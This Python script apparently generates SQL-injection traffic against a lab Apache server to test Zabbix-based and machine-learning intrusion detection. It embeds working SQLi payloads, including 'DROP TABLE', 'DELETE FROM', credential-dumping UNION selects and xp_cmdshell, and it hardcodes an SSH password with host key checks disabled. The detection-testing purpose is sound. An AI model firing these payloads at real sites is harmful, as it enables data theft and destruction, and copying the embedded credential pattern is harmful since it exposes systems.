"""
SQL-Injection attack simulator — real curl requests against Apache.

Mimics the demo:
    while true; do
      payload=$(shuf -n 1 sqli_payloads.txt)
      curl -G --data-urlencode "id=$payload" http://target/index.php > /dev/null
      sleep 0.2
    done

Real HTTP traffic into Apache's access.log. The on-host UserParameter
`/usr/local/bin/apache_log_count.py sqli` matches the URL-decoded request
line against 9 SQLi regex patterns, exposed via Zabbix item
`apache.sqli.count`. The LSTM/XGBoost models then react to the spike.

Usage:
    python simulate_sqli.py --target http://192.168.10.20/ \\
        --rate 5 --duration 180

Defaults: 5 req/s × 180s = 900 requests against Ubuntu-quannh.
"""

from __future__ import annotations

import argparse
import random
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import quote_plus

# ── Built-in payload list (covers all 9 detector patterns) ─────────
# Mix: union-select, OR-truthy, time-based, stacked, hex, quote-comment.
PAYLOADS = [
    "1' OR '1'='1",
    "1' OR 1=1--",
    "' OR 'a'='a' --",
    "admin'--",
    "1' UNION SELECT 1,2,3--",
    "1' UNION ALL SELECT NULL,NULL,NULL--",
    "1; DROP TABLE users--",
    "1; DELETE FROM accounts WHERE 1=1--",
    "1' AND SLEEP(5)--",
    "1' AND BENCHMARK(1000000,MD5('a'))--",
    "1' AND pg_sleep(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "1' UNION SELECT 0x41414141414141414141,2,3--",
    "1' /* comment */ OR /* */ 1=1 --",
    "1') OR ('1'='1",
    "' OR 1=1#",
    "1' UNION SELECT username,password FROM users--",
    "1' AND (SELECT COUNT(*) FROM users)>0--",
    "' xp_cmdshell('whoami')--",
    "1' OR EXISTS(SELECT * FROM users WHERE name='admin')--",
]

PATHS = ['/', '/index.php', '/login.php', '/search.php', '/profile.php']


def fire_one(target_base: str, payload: str, path: str, ua: str,
             timeout_s: float = 5.0) -> bool:
    """Fire a single GET with the payload as ?id=... — retries once on failure."""
    url = f'{target_base.rstrip("/")}{path}?id={quote_plus(payload)}'
    cmd = [
        'curl', '-s', '-o', '/dev/null', '-w', '%{http_code}',
        '--max-time', str(timeout_s),
        '-A', ua,
        url,
    ]
    for attempt in range(2):
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_s + 1)
            # Treat any HTTP response as a success — even 4xx/5xx means
            # the request reached Apache and is in the access log.
            if r.returncode == 0 and r.stdout.strip().isdigit():
                return True
        except subprocess.TimeoutExpired:
            pass
        if attempt == 0:
            time.sleep(0.05)
    return False


def query_remote_sqli_count(target_host: str, ssh_pass: str) -> int:
    """Ask the target what apache.sqli.count currently reports."""
    cmd = [
        'sshpass', '-p', ssh_pass, 'ssh',
        '-o', 'StrictHostKeyChecking=no',
        '-o', 'UserKnownHostsFile=/dev/null',
        '-o', 'LogLevel=ERROR',
        f'quanhn@{target_host}',
        '/usr/local/bin/apache_log_count.py sqli',
    ]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        return int(r.stdout.strip() or 0)
    except (subprocess.TimeoutExpired, ValueError):
        return -1


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument('--target', default='http://192.168.10.20/',
                   help='Apache base URL (must be the monitored Zabbix host).')
    p.add_argument('--target-host', default='192.168.10.20',
                   help='Bare hostname/IP for SSH counter polling.')
    p.add_argument('--ssh-pass', default='quan0709@')
    p.add_argument('--rate', type=float, default=5.0,
                   help='Requests per second (default 5/s = 300/min). '
                        'Apache log counter pulls a 60s window, so >20/min '
                        'should saturate the SQLi feature.')
    p.add_argument('--duration', type=int, default=180,
                   help='Total burst length in seconds (default 3 min).')
    p.add_argument('--smoke', action='store_true',
                   help='Fire 5 requests, check counter, exit.')
    p.add_argument('--payload-file', default=None,
                   help='Optional path to a payload wordlist (one per line). '
                        'Falls back to the embedded PAYLOADS list.')
    args = p.parse_args()

    payloads = PAYLOADS
    if args.payload_file:
        pf = Path(args.payload_file)
        if pf.exists():
            loaded = [ln.strip() for ln in pf.read_text(encoding='utf-8',
                                                       errors='ignore').splitlines()
                      if ln.strip() and not ln.lstrip().startswith('#')]
            if loaded:
                payloads = loaded
                print(f'[setup] loaded {len(payloads)} payloads from {pf}')
            else:
                print(f'[warn] {pf} is empty, using embedded payloads')
        else:
            print(f'[warn] {pf} not found, using embedded payloads')

    interval = 1.0 / max(0.1, args.rate)
    total = int(args.rate * args.duration) if not args.smoke else 5

    print(f'[setup] target={args.target}  rate={args.rate}/s  '
          f'duration={args.duration}s → {total} requests')
    base = query_remote_sqli_count(args.target_host, args.ssh_pass)
    print(f'[setup] baseline apache.sqli.count on target = {base}')

    sent = ok = 0
    t_start = time.time()
    next_status = t_start + 15.0
    try:
        for i in range(total):
            payload = random.choice(payloads)
            path = random.choice(PATHS)
            ua = f'Mozilla/5.0 (sqlmap/{1 + i % 5}.0)'
            now = time.time()
            if fire_one(args.target, payload, path, ua):
                ok += 1
            sent += 1

            if now >= next_status:
                live = query_remote_sqli_count(args.target_host, args.ssh_pass)
                elapsed = now - t_start
                rate = sent / elapsed
                print(f'[status] +{elapsed:5.1f}s  sent={sent:5d}  ok={ok:5d}  '
                      f'rate={rate:5.1f}/s  sqli_counter={live}')
                next_status = now + 15.0

            sleep_for = max(0.0, interval - (time.time() - now))
            if sleep_for > 0:
                time.sleep(sleep_for)
    except KeyboardInterrupt:
        print('\n[abort] stopped by user')
    finally:
        elapsed = time.time() - t_start
        final = query_remote_sqli_count(args.target_host, args.ssh_pass)
        print(f'\n[done] sent={sent} ok={ok} in {elapsed:.1f}s '
              f'(rate={sent/elapsed:.1f}/s)  final_sqli_counter={final}')

    return 0


if __name__ == '__main__':
    sys.exit(main())
